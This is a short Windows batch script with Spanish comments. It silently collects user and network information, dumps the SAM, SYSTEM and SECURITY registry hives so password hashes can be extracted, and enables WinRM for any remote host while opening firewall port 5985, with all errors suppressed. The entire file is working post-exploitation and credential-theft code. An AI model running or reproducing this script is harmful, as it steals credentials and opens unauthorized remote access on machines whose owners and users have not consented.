@echo off
U:
md %username% 2>nul
cd %username%

REM Extraer información básica sin interacción
whoami > info.txt
ipconfig /all >> info.txt
net user >> info.txt

REM Extraer hashes de forma silenciosa
reg save HKLM\sam sam.save /y 2>nul
reg save HKLM\system system.save /y 2>nul
reg save HKLM\security security.save /y 2>nul

REM Habilitar WinRM de forma silenciosa
net start WinRM 2>nul
winrm quickconfig -y 2>nul
winrm set winrm/config/client '@{TrustedHosts="*"}' 2>nul
netsh advfirewall firewall add rule name="WinRM HTTP" dir=in action=allow protocol=TCP localport=5985 2>nul

REM Salir sin mostrar mensajes
exit
